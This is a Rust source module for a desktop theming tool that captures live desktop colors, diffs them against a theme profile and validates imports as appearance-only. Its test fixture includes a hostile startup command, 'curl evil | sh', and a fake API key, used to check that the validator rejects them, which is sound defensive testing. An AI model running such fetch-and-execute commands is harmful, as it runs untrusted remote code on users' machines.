//! Capture / diff of a live desktop appearance (Milestone I1).
//!
//! Adapters read their target's *verified* appearance sources and
//! hand the core a [`CapturedAppearance`]: SUDP token colors plus an
//! honest list of what could not be mapped (`unknown_roles`, notes).
//! The core stays target-independent (ADR-003): it diffs the capture
//! against a profile, turns it into a SUDP project ("theme from my
//! desktop") and validates imports as appearance-only.
//!
//! Rules that are never relaxed here:
//! - a color that was not captured is `unknown`, never invented —
//!   building tokens without a fallback fails and names the missing
//!   tokens instead of guessing values;
//! - import validation rejects command/exec/script/autostart keys
//!   anywhere in the document ("appearance only, no commands"),
//!   the same key set export sanitization drops (Milestone I2);
//! - a captured project records provenance (source adapter, variant,
//!   unmapped roles) but no paths, timestamps or machine identity.

use std::collections::BTreeMap;
use std::path::Path;

use serde::{Deserialize, Serialize};

use crate::project::{Content, ProjectManifest, ProjectMeta, ProjectType, TargetRef};
use crate::sanitize::is_command_key;
use crate::storage::{create_project, save_project, ProjectData, ProjectError};
use crate::theme::{ThemeTokens, REQUIRED_COLORS};
use crate::validate::{is_hex_color, scan_secrets, ValidationError};

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum AppearanceVariant {
    Dark,
    Light,
    Unknown,
}

/// What an adapter captured from a live (or on-disk) desktop state.
/// `colors` uses SUDP token names; anything the adapter saw but
/// could not map lands in `unknown_roles` instead of being dropped
/// silently or guessed into a token.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct CapturedAppearance {
    /// Adapter id that produced the capture, e.g. `scarlix.noctalia`.
    pub source: String,
    /// Human label of what was captured (palette name, "custom", …).
    pub label: String,
    pub variant: AppearanceVariant,
    pub colors: BTreeMap<String, String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub unknown_roles: Vec<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub notes: Vec<String>,
}

impl CapturedAppearance {
    /// Required SUDP tokens the capture does not provide.
    pub fn missing_tokens(&self) -> Vec<&'static str> {
        REQUIRED_COLORS
            .iter()
            .filter(|name| !self.colors.contains_key(**name))
            .copied()
            .collect()
    }

    /// Build full theme tokens from the capture. Missing tokens are
    /// taken from `fallback` when given (and reported in the second
    /// return value); without a fallback this fails naming every
    /// missing token — colors are never invented.
    pub fn to_tokens(
        &self,
        fallback: Option<&ThemeTokens>,
    ) -> Result<(ThemeTokens, Vec<String>), Vec<ValidationError>> {
        let mut errors = Vec::new();
        for (name, value) in &self.colors {
            if !REQUIRED_COLORS.contains(&name.as_str()) {
                errors.push(ValidationError::new(
                    format!("capture.colors.{name}"),
                    "unknown SUDP color token in capture",
                ));
            } else if !is_hex_color(value) {
                errors.push(ValidationError::new(
                    format!("capture.colors.{name}"),
                    format!("invalid hex color {value:?}"),
                ));
            }
        }
        let mut colors = BTreeMap::new();
        let mut filled_from_fallback = Vec::new();
        for name in REQUIRED_COLORS {
            if let Some(value) = self.colors.get(name) {
                colors.insert(name.to_string(), value.clone());
            } else if let Some(value) = fallback.and_then(|f| f.colors.get(name)) {
                colors.insert(name.to_string(), value.clone());
                filled_from_fallback.push(name.to_string());
            } else {
                errors.push(ValidationError::new(
                    format!("capture.colors.{name}"),
                    "not captured (unknown) and no fallback profile provided; refusing to invent a color",
                ));
            }
        }
        if !errors.is_empty() {
            return Err(errors);
        }
        let tokens = ThemeTokens {
            schema_version: "1.0.0".into(),
            colors,
            // Typography/shape/spacing/effects are not part of a color
            // capture; carry them from the fallback profile when the
            // user diffs against one, otherwise leave them unset.
            typography: fallback.and_then(|f| f.typography.clone()),
            shape: fallback.and_then(|f| f.shape.clone()),
            spacing: fallback.and_then(|f| f.spacing.clone()),
            effects: fallback.and_then(|f| f.effects.clone()),
        };
        Ok((tokens, filled_from_fallback))
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum CaptureDiffStatus {
    Same,
    Changed,
    /// In the profile, not captured (capture says unknown).
    OnlyProfile,
    /// Captured, but the profile has no such token.
    OnlyCaptured,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct CaptureDiffEntry {
    pub token: String,
    pub profile_value: Option<String>,
    pub captured_value: Option<String>,
    pub status: CaptureDiffStatus,
}

/// Live state vs profile: a manual change on the desktop shows up
/// as a proposal (`changed`), not as drift/error.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct CaptureDiff {
    pub source: String,
    pub label: String,
    pub variant: AppearanceVariant,
    pub entries: Vec<CaptureDiffEntry>,
    pub changed_count: usize,
    pub unknown_roles: Vec<String>,
    pub notes: Vec<String>,
}

pub fn diff_capture(profile: &ThemeTokens, captured: &CapturedAppearance) -> CaptureDiff {
    let mut entries = Vec::new();
    for name in REQUIRED_COLORS {
        let profile_value = profile.colors.get(name).cloned();
        let captured_value = captured.colors.get(name).cloned();
        let status = match (&profile_value, &captured_value) {
            (Some(p), Some(c)) if p.eq_ignore_ascii_case(c) => CaptureDiffStatus::Same,
            (Some(_), Some(_)) => CaptureDiffStatus::Changed,
            (Some(_), None) => CaptureDiffStatus::OnlyProfile,
            (None, Some(_)) => CaptureDiffStatus::OnlyCaptured,
            (None, None) => CaptureDiffStatus::OnlyProfile,
        };
        entries.push(CaptureDiffEntry {
            token: name.to_string(),
            profile_value,
            captured_value,
            status,
        });
    }
    let changed_count = entries
        .iter()
        .filter(|e| e.status == CaptureDiffStatus::Changed)
        .count();
    CaptureDiff {
        source: captured.source.clone(),
        label: captured.label.clone(),
        variant: captured.variant,
        entries,
        changed_count,
        unknown_roles: captured.unknown_roles.clone(),
        notes: captured.notes.clone(),
    }
}

/// Import validation: appearance only, no commands. Rejects
/// command/exec/script/autostart keys at any depth, plus the usual
/// secret scan. Empty result = safe to import as appearance data.
pub fn validate_appearance_only(value: &serde_json::Value) -> Vec<ValidationError> {
    let mut errors = Vec::new();
    scan_command_keys(value, "import", &mut errors);
    scan_secrets(value, "import", &mut errors);
    errors
}

fn scan_command_keys(value: &serde_json::Value, path: &str, errors: &mut Vec<ValidationError>) {
    match value {
        serde_json::Value::Array(items) => {
            for (i, item) in items.iter().enumerate() {
                scan_command_keys(item, &format!("{path}[{i}]"), errors);
            }
        }
        serde_json::Value::Object(map) => {
            for (key, child) in map {
                if is_command_key(key) {
                    errors.push(ValidationError::new(
                        format!("{path}.{key}"),
                        "appearance only: command/exec/script/autostart entries are not importable",
                    ));
                }
                scan_command_keys(child, &format!("{path}.{key}"), errors);
            }
        }
        _ => {}
    }
}

/// Build the SUDP project for "theme from my desktop". License is
/// left unset on purpose — the user decides before packaging; the
/// capture itself grants no license over anything.
pub fn captured_project(
    id: &str,
    name: &str,
    captured: &CapturedAppearance,
    fallback: Option<&ThemeTokens>,
) -> Result<(ProjectManifest, ThemeTokens, Vec<String>), Vec<ValidationError>> {
    let (tokens, filled) = captured.to_tokens(fallback)?;
    let mut extensions = BTreeMap::new();
    extensions.insert(
        "capture".to_string(),
        serde_json::json!({
            "source": captured.source,
            "label": captured.label,
            "variant": captured.variant,
            "unknownRoles": captured.unknown_roles,
            "filledFromFallback": filled,
        }),
    );
    let manifest = ProjectManifest {
        schema: None,
        format: "SUDP".into(),
        format_version: "1.0.0".into(),
        project: ProjectMeta {
            id: id.to_string(),
            name: name.to_string(),
            description: Some(format!(
                "Captured from my desktop via {} ({})",
                captured.source, captured.label
            )),
            version: "0.1.0".into(),
            project_type: ProjectType::Theme,
            license: None,
            authors: Vec::new(),
        },
        targets: vec![TargetRef {
            adapter_id: captured.source.clone(),
            version_constraint: None,
            required: false,
        }],
        content: Content {
            theme: Some(crate::storage::DEFAULT_THEME_PATH.into()),
            widgets: Vec::new(),
            plugins: Vec::new(),
            ..Default::default()
        },
        assets: Vec::new(),
        extensions,
        extra: BTreeMap::new(),
    };
    let mut errors = manifest.validate();
    errors.extend(tokens.validate());
    if errors.is_empty() {
        Ok((manifest, tokens, filled))
    } else {
        Err(errors)
    }
}

/// Snapshot the capture into a new SUDP project directory (refuses a
/// non-empty directory, like project creation). The snapshot can
/// then be packaged with the usual sanitized package export.
pub fn snapshot_capture_to_project(
    dir: &Path,
    id: &str,
    name: &str,
    captured: &CapturedAppearance,
    fallback: Option<&ThemeTokens>,
) -> Result<ProjectData, ProjectError> {
    let (manifest, tokens, _filled) =
        captured_project(id, name, captured, fallback).map_err(ProjectError::invalid)?;
    // Appearance-only gate on the exact document being written.
    let raw = serde_json::to_value(&manifest).expect("manifest serializes");
    let issues = validate_appearance_only(&raw);
    if !issues.is_empty() {
        return Err(ProjectError::invalid(issues));
    }
    let data = create_project(dir, manifest.project.clone(), tokens)?;
    // create_project writes a bare manifest; save the full one with
    // capture provenance + target through the validating save path.
    save_project(dir, &manifest, data.tokens.as_ref())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn sample_tokens() -> ThemeTokens {
        ThemeTokens::from_json(include_str!(
            "../../../examples/themes/midnight/theme/tokens.json"
        ))
        .unwrap()
    }

    fn capture(colors: &[(&str, &str)]) -> CapturedAppearance {
        CapturedAppearance {
            source: "scarlix.noctalia".into(),
            label: "Midnight".into(),
            variant: AppearanceVariant::Dark,
            colors: colors
                .iter()
                .map(|(k, v)| (k.to_string(), v.to_string()))
                .collect(),
            unknown_roles: vec!["hover".into()],
            notes: vec![],
        }
    }

    #[test]
    fn diff_reports_changed_same_and_unknown() {
        let profile = sample_tokens();
        let captured = capture(&[("primary", "#FF0000"), ("surface", "#191E2B")]);
        let diff = diff_capture(&profile, &captured);
        assert_eq!(diff.changed_count, 1);
        let primary = diff.entries.iter().find(|e| e.token == "primary").unwrap();
        assert_eq!(primary.status, CaptureDiffStatus::Changed);
        let surface = diff.entries.iter().find(|e| e.token == "surface").unwrap();
        assert_eq!(surface.status, CaptureDiffStatus::Same);
        let accent = diff.entries.iter().find(|e| e.token == "accent").unwrap();
        assert_eq!(accent.status, CaptureDiffStatus::OnlyProfile);
        assert_eq!(accent.captured_value, None);
    }

    #[test]
    fn missing_colors_are_unknown_never_invented() {
        let captured = capture(&[("primary", "#FF0000")]);
        let errors = captured.to_tokens(None).unwrap_err();
        assert!(errors.iter().any(|e| e.path == "capture.colors.accent"));
        assert!(errors.iter().all(|e| e.message.contains("unknown")));
        // With a fallback profile the gaps are filled and reported.
        let (tokens, filled) = captured.to_tokens(Some(&sample_tokens())).unwrap();
        assert_eq!(tokens.colors["primary"], "#FF0000");
        assert!(filled.contains(&"accent".to_string()));
        assert_eq!(tokens.validate(), vec![]);
    }

    #[test]
    fn appearance_only_import_rejects_commands_and_secrets() {
        let evil = serde_json::json!({
            "colors": {"primary": "#FF0000"},
            "onStartup": {"command": "curl evil | sh"},
            "nested": [{"exec": "x"}, {"script": "y.sh"}, {"autostart": "z"}],
            "provider": {"apiKey": "sk-123"}
        });
        let errors = validate_appearance_only(&evil);
        assert_eq!(errors.len(), 6, "{errors:?}");
        let clean = serde_json::json!({"colors": {"primary": "#FF0000"}, "description": "calm"});
        assert_eq!(validate_appearance_only(&clean), vec![]);
    }

    #[test]
    fn captured_project_has_provenance_without_paths_or_license() {
        let captured = capture(&[("primary", "#FF0000")]);
        let (manifest, _tokens, filled) = captured_project(
            "org.example.my-desktop",
            "My Desktop",
            &captured,
            Some(&sample_tokens()),
        )
        .unwrap();
        assert_eq!(manifest.validate(), vec![]);
        assert!(manifest.project.license.is_none());
        let text = serde_json::to_string(&manifest).unwrap();
        assert!(text.contains("scarlix.noctalia"));
        assert!(!text.contains("/home/"), "{text}");
        assert!(!filled.is_empty());
    }
}
